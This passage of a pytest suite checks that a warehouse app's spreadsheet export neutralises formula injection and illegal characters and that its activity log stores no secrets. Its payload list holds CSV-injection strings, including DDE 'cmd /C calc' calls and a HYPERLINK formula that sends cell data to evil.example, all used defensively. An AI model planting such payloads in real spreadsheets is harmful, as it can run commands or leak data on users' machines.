# ruff: noqa: F811
"""Independent verification of ticket #10「學習證據與匯出」 (spec #1, stories 3, 4, 5, 6, 7 and the shared constraints).

Maps to docs/test-plans/ticket-10.md. Service-level tests run on in-memory SQLite via the shared `repos`
fixture; HTTP tests go through TestClient (the page seam). Export files are read back twice: through
openpyxl and as raw XML out of the zip (so "no formula" does not rest on one library's view). Photo files
only go to pytest's `tmp_path`. The pool and race tests use a migrated SQLite file, one session per thread.
"""

import ast
import base64
import io
import json
import re
import threading
import time
import zipfile
from datetime import date, datetime, timedelta, timezone
from email.message import Message
from pathlib import Path

import openpyxl
import pytest
from fastapi.testclient import TestClient
from itsdangerous import TimestampSigner
from sqlalchemy import create_engine, event, insert
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import QueuePool

from app.config import Settings
from app.db import Base, get_session
from app.main import create_app
from app.models import (
    ActivityLog,
    Document,
    DocumentLine,
    Feedback,
    GtinBinding,
    Item,
    Movement,
    Photo,
    User,
)
from app.photos import LocalPhotoStore
from app.repositories import Repositories
from app.repositories.activity import ActivityRepo
from app.repositories.export import SHEETS as EXPORT_SHEETS
from app.repositories.export import ExportRepo
from app.seed import seed_warehouses
from app.services import evidence
from app.services.accounts import create_user
from app.services.errors import InvalidInput
from app.services.evidence import (
    DUPLICATE_WINDOW,
    MAX_CELL_CHARS,
    MAX_FEEDBACK_LENGTH,
    MAX_LOGGED_PATH,
    MAX_SCREEN_LENGTH,
    TAIPEI,
    export_filename,
    export_workbook,
    screen_or_home,
    submit_feedback,
)

from test_photo_races import filedb, run_in_threads  # noqa: F401  (filedb is a fixture)
from test_web_loans import COMPANY, doc_id, label, make_tray, open_loan, post, tray_s1  # noqa: F401
from test_web_returns import open_return, shipped  # noqa: F401

ROOT = Path(__file__).resolve().parents[2]
APP = ROOT / "app"
JPEG = b"\xff\xd8\xff\xe0\x00\x10JFIF" + b"j" * 40
PNG = b"\x89PNG\r\n\x1a\n" + b"p" * 40
SHEETS = [
    "movements",
    "documents",
    "document_lines",
    "items",
    "gtin_bindings",
    "photos",
    "activity_log",
    "feedback",
]
HEADERS = {
    "movements": [
        "id",
        "document_id",
        "item_code",
        "lot",
        "mfg_date",
        "exp_date",
        "qty",
        "from_wh",
        "from_tray",
        "to_wh",
        "to_tray",
        "reverses_id",
        "created_by",
        "created_by_username",
        "created_at",
    ],
    "documents": [
        "id",
        "kind",
        "number",
        "status",
        "from_wh",
        "to_wh",
        "tray_no",
        "loan_id",
        "pairing_overridden",
        "needs_physical_check",
        "physical_check_reason",
        "created_by",
        "created_by_username",
        "created_at",
        "submitted_at",
    ],
    "document_lines": [
        "id",
        "document_id",
        "item_code",
        "lot",
        "mfg_date",
        "exp_date",
        "qty",
        "confirmed_qty",
        "source",
        "source_tray",
        "removed",
        "reason",
        "expiry_reason",
        "used_qty",
        "created_at",
    ],
    "items": ["code", "name", "spec", "registered"],
    "gtin_bindings": ["gtin", "item_code", "bound_by", "bound_by_username", "bound_at"],
    "photos": [
        "id",
        "document_id",
        "key",
        "uploaded_by",
        "uploaded_by_username",
        "created_at",
    ],
    "activity_log": [
        "id",
        "user_id",
        "user_id_username",
        "at",
        "method",
        "path",
        "status_code",
    ],
    "feedback": [
        "id",
        "user_id",
        "user_id_username",
        "at",
        "screen",
        "text",
        "photo_key",
    ],
}


# ------------------------------------------------------------------------------------ helpers


def load(data: bytes):
    return openpyxl.load_workbook(io.BytesIO(data))


def export_of(repos):
    return export_workbook(repos)


def rows_of(wb, name):
    data = list(wb[name].iter_rows(values_only=True))
    return [dict(zip(data[0], r)) for r in data[1:]]


def raw_xml(data: bytes) -> dict[str, str]:
    z = zipfile.ZipFile(io.BytesIO(data))
    return {n: z.read(n).decode("utf-8") for n in z.namelist() if n.endswith(".xml")}


def all_text(data: bytes) -> str:
    return "\n".join(raw_xml(data).values())


def formula_cells(wb):
    return [
        c.coordinate
        for ws in wb
        for row in ws.iter_rows()
        for c in row
        if c.data_type == "f"
    ]


def logged(repos):
    repos.session.expire_all()
    return [
        (a.method, a.path, a.status_code, a.user_id)
        for a in repos.activity.list_activity()
    ]


def new_user(repos, name="u2") -> User:
    return create_user(repos, name, name.upper(), "pw")


def cookie_for(app, payload: dict) -> str:
    """A session cookie signed with the app's secret (what a copied or stale cookie looks like)."""
    data = base64.b64encode(json.dumps(payload).encode("utf-8"))
    return TimestampSigner("test-secret").sign(data).decode("utf-8")


def other_client(app, cookie: str | None = None, **kwargs) -> TestClient:
    c = TestClient(app, headers={"Origin": "http://testserver"}, **kwargs)
    if cookie is not None:
        c.cookies.set("session", cookie)
    return c


def hrefs(page: str) -> list[str]:
    return re.findall(r'href="([^"]*)"', page)


# ------------------------------------------------ 1. formula injection on every sheet and column

FORMULAS = {
    "=1+1": "'=1+1",
    "+1+1": "'+1+1",
    "-1+1": "'-1+1",
    "@SUM(1,1)": "'@SUM(1,1)",
    "\t=1+1": "'\t=1+1",
    "\r=1+1": "'\n=1+1",  # a bare CR is read back as a line feed by any XML parser
    '=HYPERLINK("http://evil.example/?x="&A1,"click")': '\'=HYPERLINK("http://evil.example/?x="&A1,"click")',
    "=cmd|' /C calc'!A0": "'=cmd|' /C calc'!A0",
    "+cmd|' /C calc'!A0": "'+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0": "'-2+3+cmd|' /C calc'!A0",
    '=DDE("cmd";"/C calc";"1")': '\'=DDE("cmd";"/C calc";"1")',
    "@SUM(A1:A9)*cmd|' /C calc'!A0": "'@SUM(A1:A9)*cmd|' /C calc'!A0",
    "=1+1\n=2+2": "'=1+1\n=2+2",
    "\x00=1+1": "'=1+1",  # the illegal character goes first, then the value is checked
    "\x01\x02\x1f=1+1": "'=1+1",
    "=": "'=",
    "+": "'+",
    "-": "'-",
    "@": "'@",
}
# Spreadsheets never evaluate a stored string; these start with blanks, so they are not prefixed (observation).
WHITESPACE_LED = [" =1+1", "  +1", "\n=1+1", " =1+1", "　=1+1", "​=1+1"]


def populate_every_column(session, payload: str, user_ids: dict) -> None:
    """One row in every export table with `payload` in every text column (SQLite does not enforce foreign keys)."""
    uid = user_ids[payload]
    p = payload
    session.add_all(
        [
            Item(code=p, name=p, spec=p),
            GtinBinding(gtin=p, item_code=p, bound_by=uid),
            Document(
                kind=p,
                number=p,
                status=p,
                from_wh=p,
                to_wh=p,
                tray_no=p,
                physical_check_reason=p,
                created_by=uid,
            ),
            Movement(
                item_code=p,
                lot=p,
                qty=1,
                from_wh=p,
                from_tray=p,
                to_wh=p,
                to_tray=p,
                created_by=uid,
            ),
            ActivityLog(user_id=uid, method=p, path=p, status_code=200),
            Feedback(user_id=uid, screen=p, text=p, photo_key=p),
        ]
    )
    session.flush()
    doc = session.query(Document).filter_by(number=p).one()
    session.add_all(
        [
            DocumentLine(
                document_id=doc.id,
                item_code=p,
                lot=p,
                qty=1,
                source=p,
                source_tray=p,
                reason=p,
                expiry_reason=p,
            ),
            Photo(document_id=doc.id, key=p, uploaded_by=uid),
        ]
    )
    session.commit()


def string_columns(model) -> list[str]:
    return [c.key for c in model.__table__.columns if c.type.python_type is str]


def test_the_checked_columns_are_every_text_column_of_every_sheet():
    """Guards the generic injection test below: a new text column in the export must be listed here."""
    seen = {name: string_columns(model) for name, (model, _) in EXPORT_SHEETS.items()}
    assert seen == {
        "movements": ["item_code", "lot", "from_wh", "from_tray", "to_wh", "to_tray"],
        "documents": [
            "kind",
            "number",
            "status",
            "from_wh",
            "to_wh",
            "tray_no",
            "physical_check_reason",
        ],
        "document_lines": [
            "item_code",
            "lot",
            "source",
            "source_tray",
            "reason",
            "expiry_reason",
        ],
        "items": ["code", "name", "spec"],
        "gtin_bindings": ["gtin", "item_code"],
        "photos": ["key"],
        "activity_log": ["method", "path"],
        "feedback": ["screen", "text", "photo_key"],
    }


def test_every_text_column_of_every_sheet_neutralises_every_formula_payload(
    session, repos
):
    ids = {}
    for p in FORMULAS:
        u = User(username=p, display_name=p, password_hash="h")
        session.add(u)
        session.flush()
        ids[p] = u.id
    session.commit()
    for p in FORMULAS:
        populate_every_column(session, p, ids)
    data = export_of(repos)
    wb = load(data)
    assert formula_cells(wb) == []
    assert not re.search(
        r"<f[ >]", all_text(data)
    )  # nor a formula element in any sheet part
    wanted = set(FORMULAS.values())
    checked = 0
    for name, (model, user_cols) in EXPORT_SHEETS.items():
        rows = rows_of(wb, name)
        assert len(rows) == len(FORMULAS), name
        text_cols = string_columns(model) + [f"{c}_username" for c in user_cols]
        by_payload = {}
        for row in rows:
            for col in text_cols:
                value = row[col]
                if (
                    value is None
                ):  # a column the row left empty (the activity log has none; nullable ones are filled)
                    continue
                assert value in wanted, (name, col, value)
                assert value.startswith("'"), (name, col, value)
                by_payload.setdefault(col, set()).add(value)
                checked += 1
        for col in text_cols:
            assert by_payload[col] == wanted, (name, col)
    assert (
        checked == len(FORMULAS) * 36
    )  # every payload in each of the 36 text cells of the eight sheets


def test_every_header_cell_and_every_sheet_name_is_plain_text(repos):
    wb = load(export_of(repos))
    for name, headers in HEADERS.items():
        assert [c.value for c in wb[name][1]] == headers
        assert all(c.data_type == "s" for c in wb[name][1])


@pytest.mark.parametrize("payload", WHITESPACE_LED)
def test_text_led_by_a_blank_before_the_equals_sign_stays_a_string_cell(repos, payload):
    repos.items.upsert("W1", payload, "")
    repos.commit()
    data = export_of(repos)
    wb = load(data)
    [row] = rows_of(wb, "items")
    assert row["name"] in (
        payload,
        "'" + payload,
    )  # kept as typed, or quoted: either is safe
    assert formula_cells(wb) == [] and not re.search(r"<f[ >]", all_text(data))
    cell = next(
        c for r in wb["items"].iter_rows(min_row=2) for c in r if c.value == row["name"]
    )
    assert cell.data_type == "s"


def test_a_prefixed_value_keeps_its_original_text_after_the_quote(repos):
    for i, p in enumerate(FORMULAS):
        repos.items.upsert(f"K{i:02d}", p, "")
    repos.commit()
    names = [r["name"] for r in rows_of(load(export_of(repos)), "items")]
    assert names == [FORMULAS[p] for p in FORMULAS]


def test_numbers_dates_and_booleans_are_not_turned_into_text(repos, user):
    repos.items.upsert("N1", "品", "")
    repos.session.add(
        Movement(
            item_code="N1",
            lot="L",
            qty=-5,
            from_wh="冠亞倉",
            to_wh="冠亞暫存倉",
            created_by=user.id,
            exp_date=date(2026, 12, 31),
        )
    )
    repos.commit()
    [m] = rows_of(load(export_of(repos)), "movements")
    assert m["qty"] == -5 and isinstance(
        m["qty"], int
    )  # a negative quantity is a number, not '-5
    assert m["exp_date"] == datetime(2026, 12, 31) and m["mfg_date"] is None
    [i] = rows_of(load(export_of(repos)), "items")
    assert i["registered"] is True


# ------------------------------------------- 1b. formulas that arrive through the real pages


def test_payloads_typed_into_real_forms_come_out_as_inert_text(
    logged_in_client, repos, bound_item
):
    c = logged_in_client
    evil = "=cmd|' /C calc'!A0"
    make_tray(c, [evil, "=1+1"], tray_no='=HYPERLINK("http://evil.example")')
    path = open_loan(c, tray_no='=HYPERLINK("http://evil.example")')
    assert post(c, f"{path}/scan", raw=label("@SUMX")).status_code == 303
    assert (
        c.post(
            "/feedback", data={"screen": "/loans/1", "text": "=1+1 回報"}
        ).status_code
        == 200
    )
    unlisted = post(c, "/baseline", to_wh=COMPANY, tray_no="+1").headers["location"]
    r = post(
        c,
        f"{unlisted}/unregistered",
        raw="(01)09506000134352(10)-1",
        reason="=1+1 原因",
    )
    assert r.status_code == 303, r.text
    c.post(
        "/items/import",
        files={
            "file": (
                "r.csv",
                "品項編碼,品項名稱,規格\n=A1,+名稱,@規格\n".encode(),
                "text/csv",
            )
        },
    )
    data = c.get("/export").content
    wb = load(data)
    assert formula_cells(wb) == [] and not re.search(r"<f[ >]", all_text(data))
    flat = [
        v
        for ws in wb
        for row in ws.iter_rows(values_only=True)
        for v in row
        if isinstance(v, str)
    ]
    for payload in (
        "=cmd|' /C calc'!A0",
        "=1+1",
        '=HYPERLINK("http://evil.example")',
        "@SUMX",
        "=1+1 原因",
        "=1+1 回報",
    ):
        assert "'" + payload in flat, payload
        assert payload not in flat, payload  # never stored bare in a cell
    assert "'=A1" in flat and "'+名稱" in flat and "'@規格" in flat


def test_an_account_name_that_looks_like_a_formula_is_neutralised_in_every_username_column(
    repos,
):
    evil = new_user(repos, "=cmd|' /C calc'!A0")
    repos.session.add_all(
        [
            ActivityLog(user_id=evil.id, method="GET", path="/", status_code=200),
            Feedback(user_id=evil.id, screen="/", text="x"),
            GtinBinding(gtin="g", item_code="i", bound_by=evil.id),
            Movement(item_code="i", qty=1, from_wh="a", to_wh="b", created_by=evil.id),
        ]
    )
    repos.commit()
    wb = load(export_of(repos))
    names = [
        r[f"{col}_username"]
        for sheet, col in (
            ("activity_log", "user_id"),
            ("feedback", "user_id"),
            ("gtin_bindings", "bound_by"),
            ("movements", "created_by"),
        )
        for r in rows_of(wb, sheet)
    ]
    assert names == ["'=cmd|' /C calc'!A0"] * 4 and formula_cells(wb) == []


# -------------------------------------- 2. illegal, control and very long characters in cells

C0_ILLEGAL = [
    chr(c) for c in list(range(0, 9)) + [0x0B, 0x0C] + list(range(0x0E, 0x20))
]
XML_FINE_CONTROLS = ["\t", "\n", "\r"]


@pytest.mark.parametrize("char", C0_ILLEGAL, ids=lambda c: f"U+{ord(c):04X}")
def test_an_xml_illegal_control_character_in_a_cell_is_dropped_and_the_export_still_loads(
    repos, char
):
    repos.items.upsert("C1", f"a{char}b", f"{char}{char}")
    repos.commit()
    wb = load(export_of(repos))
    [row] = rows_of(wb, "items")
    assert row["name"] == "ab" and (row["spec"] in ("", None))


@pytest.mark.parametrize("code", list(range(0x7F, 0xA0)))
def test_delete_and_c1_controls_never_stop_the_export(repos, code):
    repos.items.upsert("C2", f"a{chr(code)}b", "")
    repos.commit()
    [row] = rows_of(load(export_of(repos)), "items")
    assert row["name"] in (f"a{chr(code)}b", "ab")


@pytest.mark.parametrize("char", ["￾", "￿"], ids=["U+FFFE", "U+FFFF"])
def test_the_xml_noncharacters_do_not_make_the_workbook_unreadable(repos, char):
    """U+FFFE/U+FFFF are valid UTF-8 but not allowed in XML 1.0; one such value used to make the whole file unparsable."""
    repos.items.upsert("C3", f"a{char}b", "")
    repos.commit()
    data = export_of(repos)
    for name, text in raw_xml(data).items():
        assert char not in text, name
    wb = load(data)  # raises ParseError when the sheet part is not well-formed
    assert rows_of(wb, "items")[0]["name"] in ("ab", f"a{char}b")


def test_a_feedback_with_an_xml_noncharacter_cannot_poison_the_researchers_export(
    logged_in_client,
):
    logged_in_client.post("/feedback", data={"screen": "/", "text": "價格￿表"})
    r = logged_in_client.get("/export")
    assert r.status_code == 200
    load(r.content)  # must still open


def test_a_visited_path_with_an_xml_noncharacter_cannot_poison_the_researchers_export(
    logged_in_client,
):
    assert logged_in_client.get("/%EF%BF%BFx").status_code == 404
    load(logged_in_client.get("/export").content)


def test_every_xml_part_of_a_busy_export_is_well_formed(logged_in_client):
    import xml.parsers.expat as expat

    logged_in_client.post(
        "/feedback", data={"screen": "/", "text": "一 二\u0085三 四 \U0001f600 <&>\"'"}
    )
    logged_in_client.get("/items?q=%E2%80%AE%00%01")
    for name, text in raw_xml(logged_in_client.get("/export").content).items():
        expat.ParserCreate().Parse(text.encode("utf-8"), True)


def test_surrogates_cannot_reach_the_export_because_the_database_refuses_them(repos):
    with pytest.raises(UnicodeEncodeError):
        repos.items.upsert("S1", "a\ud800b", "")
        repos.commit()
    repos.rollback()
    assert rows_of(load(export_of(repos)), "items") == []


@pytest.mark.parametrize(
    "length", [MAX_CELL_CHARS - 1, MAX_CELL_CHARS, MAX_CELL_CHARS + 1, 100_000]
)
def test_very_long_values_are_cut_to_the_cell_limit(repos, length):
    repos.items.upsert("L1", "字" * length, "x" * length)
    repos.commit()
    [row] = rows_of(load(export_of(repos)), "items")
    assert len(row["name"]) == min(length, MAX_CELL_CHARS) and len(row["spec"]) == min(
        length, MAX_CELL_CHARS
    )


def test_a_very_long_formula_is_still_neutralised_and_within_the_limit(repos):
    repos.items.upsert("L2", "=" + "1+" * 30000, "")
    repos.commit()
    [row] = rows_of(load(export_of(repos)), "items")
    assert len(row["name"]) <= MAX_CELL_CHARS and row["name"].startswith("'=1+1+")


def test_a_very_long_value_with_illegal_characters_inside_is_cleaned_before_it_is_cut(
    repos,
):
    repos.items.upsert("L3", ("\x00" * 5 + "字") * 20000, "")
    repos.commit()
    [row] = rows_of(load(export_of(repos)), "items")
    assert row["name"] == "字" * 20000


def test_long_text_in_every_text_column_exports_without_error(session, repos):
    u = User(username="x" * 5000, display_name="d", password_hash="h")
    session.add(u)
    session.flush()
    big = "字" * 40000
    session.add_all(
        [
            Document(
                kind=big,
                number=big,
                status=big,
                from_wh=big,
                to_wh=big,
                tray_no=big,
                physical_check_reason=big,
                created_by=u.id,
            ),
            Movement(
                item_code=big,
                lot=big,
                qty=1,
                from_wh=big,
                from_tray=big,
                to_wh=big,
                to_tray=big,
                created_by=u.id,
            ),
            Feedback(user_id=u.id, screen=big, text=big, photo_key=big),
            ActivityLog(user_id=u.id, method=big, path=big, status_code=1),
        ]
    )
    session.commit()
    wb = load(export_of(repos))
    assert (
        max(
            len(v)
            for ws in wb
            for row in ws.iter_rows(values_only=True)
            for v in row
            if isinstance(v, str)
        )
        <= MAX_CELL_CHARS
    )


def test_underscore_x_escape_look_alikes_are_not_changed_into_other_characters(repos):
    """A spreadsheet reads _x0041_ as an escape for 'A'; the stored text must come back as it was."""
    text = "批號 _x0041_ 與 _x000D_"
    repos.items.upsert("E1", text, "")
    repos.commit()
    [row] = rows_of(load(export_of(repos)), "items")
    assert row["name"] == text


# ------------------------------------------------------------------ 3. the activity log


def test_the_log_keeps_time_method_path_status_and_user_and_nothing_else(
    logged_in_client, repos, user_with_password
):
    logged_in_client.get(
        "/items?q=ABC&token=T0K3N-1234",
        headers={"User-Agent": "UA-SECRET", "X-Forwarded-For": "9.9.9.9"},
    )
    entry = repos.activity.list_activity()[-1]
    assert (entry.method, entry.path, entry.status_code, entry.user_id) == (
        "GET",
        "/items",
        200,
        user_with_password.id,
    )
    columns = {c.key for c in ActivityLog.__table__.columns}
    assert columns == {"id", "user_id", "at", "method", "path", "status_code"}


def test_the_log_never_holds_query_strings_bodies_passwords_tokens_or_photo_paths(
    logged_in_client, repos, user_with_password, tmp_path
):
    c = logged_in_client
    c.get("/items?q=QUERY-SECRET&token=TOKEN-SECRET&password=PW-SECRET")
    c.get("/feedback?screen=/loans/1%3Fx%3DSCREEN-SECRET")
    c.post(
        "/feedback",
        data={"screen": "/", "text": "BODY-SECRET"},
        files={"photos": ("PHOTO-NAME.jpg", JPEG, "image/jpeg")},
    )
    c.post("/login", data={"username": "alice", "password": "PW-SECRET-2"})
    c.post(
        "/items/import",
        files={"file": ("UPLOAD-NAME.csv", b"x,y\nBODY-SECRET-2,1\n", "text/csv")},
    )
    c.post("/feedback", data={"screen": "//evil.example", "text": "BODY-SECRET-3"})
    key = repos.activity.list_feedback()[0].photo_key
    c.get(f"/photos/{key}?download=1")
    c.get(
        "/",
        headers={
            "Authorization": "Bearer BEARER-SECRET",
            "Cookie": c.headers.get("cookie", ""),
        },
    )
    dump = repr(
        [
            (a.user_id, a.at, a.method, a.path, a.status_code)
            for a in repos.activity.list_activity()
        ]
    )
    cookie = c.cookies.get("session")
    for secret in (
        "SECRET",
        "token",
        "TOKEN",
        "password",
        "PW-",
        "PHOTO-NAME",
        "UPLOAD-NAME",
        key,
        "BEARER",
        cookie,
        user_with_password.password_hash,
    ):
        assert secret not in dump, secret
    activity_xml = "\n".join(
        t for n, t in raw_xml(c.get("/export").content).items() if "sheet7" in n
    )
    for secret in (
        "SECRET",
        "TOKEN",
        "BEARER",
        cookie,
        user_with_password.password_hash,
    ):
        assert secret not in activity_xml, secret


def test_status_codes_of_every_kind_of_request_are_recorded(
    app, logged_in_client, repos, user_with_password
):
    uid = user_with_password.id
    c = logged_in_client
    c.get("/")  # 200
    c.get("/export")  # 200 (a download)
    c.get("/no-such-page")  # 404
    c.get("/returns/999999")  # 404 from the service (NotFound handler)
    c.get("/loans/abc")  # 422
    c.post("/export")  # 405
    c.post(
        "/feedback", data={"screen": "/", "text": "x"}
    )  # 303 then 200 (the TestClient follows it)
    c.post("/feedback", data={"screen": "/", "text": ""})  # 400
    c.post(
        "/feedback",
        data={"screen": "/", "text": "x"},
        headers={"Origin": "http://evil.example"},
    )  # 403
    c.post(
        "/feedback", data={"screen": "/", "text": "x"}, headers={"Origin": ""}
    )  # 403 (no origin)
    c.post(
        "/login", data={"username": "alice", "password": "wrong"}
    )  # 200, the form again
    c.post(
        "/login", data={"username": "alice", "password": "pw"}, follow_redirects=False
    )  # 303
    c.post("/logout", follow_redirects=False)  # 303
    expected = [
        ("GET", "/", 200),
        ("GET", "/export", 200),
        ("GET", "/no-such-page", 404),
        ("GET", "/returns/999999", 404),
        ("GET", "/loans/abc", 422),
        ("POST", "/export", 405),
        ("POST", "/feedback", 303),
        ("GET", "/feedback", 200),
        ("POST", "/feedback", 400),
        ("POST", "/feedback", 403),
        ("POST", "/feedback", 403),
        ("POST", "/login", 200),
        ("POST", "/login", 303),
        ("POST", "/logout", 303),
    ]
    assert [(m, p, s) for m, p, s, u in logged(repos)] == expected
    assert {u for *_, u in logged(repos)} == {uid}


def test_a_crashing_page_a_handled_http_error_and_a_raised_error_after_the_response_started(
    app, repos, logged_in_client
):
    from fastapi import HTTPException

    @app.get("/boom")
    def boom():
        raise RuntimeError("boom")

    @app.get("/teapot")
    def teapot():
        raise HTTPException(status_code=418)

    @app.get("/unavailable")
    def unavailable():
        raise HTTPException(status_code=503)

    c = other_client(
        app, logged_in_client.cookies.get("session"), raise_server_exceptions=False
    )
    assert c.get("/boom").status_code == 500
    assert c.get("/teapot").status_code == 418
    assert c.get("/unavailable").status_code == 503
    assert [(m, p, s) for m, p, s, _ in logged(repos)][-3:] == [
        ("GET", "/boom", 500),
        ("GET", "/teapot", 418),
        ("GET", "/unavailable", 503),
    ]


def test_logout_is_recorded_for_the_user_who_left_and_the_old_cookie_is_then_anonymous(
    app, repos, logged_in_client, user_with_password
):
    cookie = logged_in_client.cookies.get("session")
    assert logged_in_client.post("/logout", follow_redirects=False).status_code == 303
    assert logged(repos) == [("POST", "/logout", 303, user_with_password.id)]
    stale = other_client(app, cookie)
    assert stale.get("/", follow_redirects=False).status_code == 303
    assert stale.post("/logout", follow_redirects=False).status_code == 303
    assert (
        stale.post(
            "/feedback", data={"screen": "/", "text": "x"}, follow_redirects=False
        ).status_code
        == 303
    )
    assert len(logged(repos)) == 1  # nothing a revoked cookie does is logged


def test_a_failed_login_by_a_visitor_leaves_no_trace_and_one_by_a_logged_in_user_stores_no_password(
    app, repos, client, user_with_password
):
    assert (
        client.post(
            "/login", data={"username": "alice", "password": "WRONG-PW"}
        ).status_code
        == 200
    )
    assert (
        client.post(
            "/login", data={"username": "nobody", "password": "WRONG-PW"}
        ).status_code
        == 200
    )
    assert logged(repos) == []
    client.post(
        "/login", data={"username": "alice", "password": "pw"}, follow_redirects=False
    )
    client.post("/login", data={"username": "alice", "password": "WRONG-PW"})
    assert logged(repos) == [("POST", "/login", 200, user_with_password.id)]
    assert "WRONG-PW" not in repr(repos.activity.list_activity()[0].__dict__)


@pytest.mark.parametrize(
    "payload",
    [
        {"user_id": 99999, "session_version": 0},
        {"user_id": 1, "session_version": 12345},
        {"user_id": None, "session_version": 0},
        {"user_id": "abc", "session_version": 0},
        {"user_id": -1, "session_version": 0},
        {"user_id": 1.5},
        {},
    ],
)
def test_a_cookie_for_a_missing_user_or_the_wrong_version_is_a_visitor_and_never_a_500(
    app, repos, user_with_password, payload
):
    c = other_client(app, cookie_for(app, payload), raise_server_exceptions=False)
    for path in ("/", "/items", "/export"):
        r = c.get(path, follow_redirects=False)
        assert r.status_code == 303 and r.headers["location"] == "/login", (
            path,
            r.status_code,
        )
    assert logged(repos) == []


@pytest.mark.parametrize(
    "cookie", ["", "garbage", "a.b.c", "x" * 5000, "eyJ1c2VyX2lkIjogMX0=.AAAAAA.BBBB"]
)
def test_a_forged_or_broken_cookie_is_a_visitor_and_never_a_500(app, repos, cookie):
    c = other_client(app, cookie, raise_server_exceptions=False)
    assert c.get("/", follow_redirects=False).status_code == 303
    assert logged(repos) == []


def test_static_files_and_photos_are_excluded_in_every_spelling_but_nothing_else_is(
    logged_in_client, repos
):
    c = logged_in_client
    for path in (
        "/static/htmx.min.js",
        "/static/htmx.min.js?v=1",
        "/static/nothing",
        "/static",
        "/static/",
        "/photos/abc",
        "/photos/" + "a" * 32 + ".jpg",
        "/photos",
    ):
        c.get(path, follow_redirects=False)
    assert logged(repos) == []
    for path in (
        "/Static/htmx.min.js",
        "/PHOTOS/x",
        "/photo/x",
        "/statics",
        "/photosx/a",
        "/x/static/y",
        "/xphotos",
    ):
        c.get(path, follow_redirects=False)
    assert [p for _, p, _, _ in logged(repos)] == [
        "/Static/htmx.min.js",
        "/PHOTOS/x",
        "/photo/x",
        "/statics",
        "/photosx/a",
        "/x/static/y",
        "/xphotos",
    ]


def test_the_log_time_is_the_moment_of_the_request_in_utc_and_ids_follow_the_order_of_requests(
    logged_in_client, repos
):
    before = datetime.now(timezone.utc)
    for path in ("/items", "/inbound", "/loans", "/returns"):
        logged_in_client.get(path)
    after = datetime.now(timezone.utc)
    entries = repos.activity.list_activity()[-4:]
    assert [e.path for e in entries] == ["/items", "/inbound", "/loans", "/returns"]
    stamps = [e.at.replace(tzinfo=timezone.utc) for e in entries]
    assert (
        stamps == sorted(stamps)
        and before - timedelta(seconds=2) <= stamps[0]
        and stamps[-1] <= after + timedelta(seconds=2)
    )


def test_a_path_is_stored_as_the_server_saw_it_with_control_characters_escaped_and_cut_at_the_limit(
    logged_in_client, repos
):
    logged_in_client.get("/a%00b%1b%7f%C2%85c")
    logged_in_client.get("/" + "z" * 4000)
    logged_in_client.get("/%E4%B8%AD%E6%96%87")
    paths = [p for _, p, _, _ in logged(repos)]
    assert (
        paths[0] == "/a%00b%1B%7F%85c"
        and len(paths[1]) == MAX_LOGGED_PATH
        and paths[2] == "/中文"
    )


def test_a_failing_write_never_breaks_a_page_and_leaves_the_next_request_logged(
    logged_in_client, repos, monkeypatch
):
    def broken_write(r, user_id, method, path, status):
        r.session.add(
            ActivityLog(user_id=user_id, method=None, path=path, status_code=status)
        )  # NOT NULL fails on flush
        r.commit()

    monkeypatch.setattr(evidence, "log_request", broken_write)
    for _ in range(3):
        assert logged_in_client.get("/items").status_code == 200
        assert (
            logged_in_client.post(
                "/feedback", data={"screen": "/", "text": f"t{_}"}
            ).status_code
            == 200
        )
    monkeypatch.undo()
    assert logged(repos) == [] or all(p != "/items" for _, p, _, _ in logged(repos))
    assert logged_in_client.get("/items").status_code == 200
    assert logged(repos)[-1][:3] == ("GET", "/items", 200)
    assert len(repos.activity.list_feedback()) == 3  # the pages did their own work


def test_a_failing_log_table_does_not_break_the_page_or_the_feedback(
    logged_in_client, repos, monkeypatch
):
    def fail(self, *a, **k):
        raise OSError("disk full")

    monkeypatch.setattr(ActivityRepo, "log", fail)
    assert logged_in_client.get("/").status_code == 200
    assert (
        logged_in_client.post(
            "/feedback", data={"screen": "/", "text": "還是收得到"}
        ).status_code
        == 200
    )
    assert len(repos.activity.list_feedback()) == 1


def test_a_database_that_cannot_open_for_the_log_never_breaks_the_page(
    app, repos, logged_in_client, monkeypatch
):
    """The page's own session works; the extra session the log asks for fails every time."""
    real = app.dependency_overrides[get_session]
    from app.web import activity

    monkeypatch.setattr(
        activity,
        "_with_repos",
        lambda a, work: (_ for _ in ()).throw(ConnectionError("down")),
    )
    assert logged_in_client.get("/").status_code == 200
    assert logged_in_client.get("/no-such").status_code == 404
    assert real is app.dependency_overrides[get_session]


def test_the_log_stays_correct_when_two_clerks_work_at_once(
    app, repos, logged_in_client, user_with_password
):
    second = new_user(repos, "bob")
    c2 = TestClient(app, headers={"Origin": "http://testserver"})
    assert (
        c2.post(
            "/login", data={"username": "bob", "password": "pw"}, follow_redirects=False
        ).status_code
        == 303
    )
    logged_in_client.get("/items")
    c2.get("/loans")
    logged_in_client.get("/returns")
    assert logged(repos) == [
        ("GET", "/items", 200, user_with_password.id),
        ("GET", "/loans", 200, second.id),
        ("GET", "/returns", 200, user_with_password.id),
    ]


# ------------------------------------------- 3b. the pool is not exhausted by the log (one connection at a time)


def pooled_app(tmp_path, size):
    engine = create_engine(
        f"sqlite:///{tmp_path}/pool.db",
        poolclass=QueuePool,
        pool_size=size,
        max_overflow=0,
        pool_timeout=4,
        connect_args={"check_same_thread": False, "timeout": 30},
    )
    Base.metadata.create_all(engine)
    maker = sessionmaker(engine)
    with maker() as s:
        seed_warehouses(s)
        create_user(Repositories(s), "alice", "Alice", "pw")
    app = create_app(
        Settings(
            secret_key="test-secret",
            database_url="sqlite://",
            photo_dir=str(tmp_path / "p"),
        )
    )

    def provide():
        with maker() as s:
            yield s

    app.dependency_overrides[get_session] = provide
    return app, engine, maker


def test_a_pool_of_one_connection_serves_a_burst_of_pages_posts_and_exports(tmp_path):
    app, engine, maker = pooled_app(tmp_path, 1)
    base = TestClient(app, headers={"Origin": "http://testserver"})
    assert (
        base.post(
            "/login",
            data={"username": "alice", "password": "pw"},
            follow_redirects=False,
        ).status_code
        == 303
    )
    cookie = base.cookies.get("session")
    results, errors = [], []

    def visit(i):
        def run():
            try:
                c = other_client(app, cookie)
                if i % 3 == 0:
                    results.append(c.get("/items").status_code)
                elif i % 3 == 1:
                    results.append(
                        c.post(
                            "/feedback",
                            data={"screen": "/", "text": f"回報{i}"},
                            follow_redirects=False,
                        ).status_code
                    )
                else:
                    results.append(c.get("/export").status_code)
            except BaseException as e:  # a pool timeout shows up here
                errors.append(repr(e))

        return run

    started = time.monotonic()
    run_in_threads([visit(i) for i in range(12)])
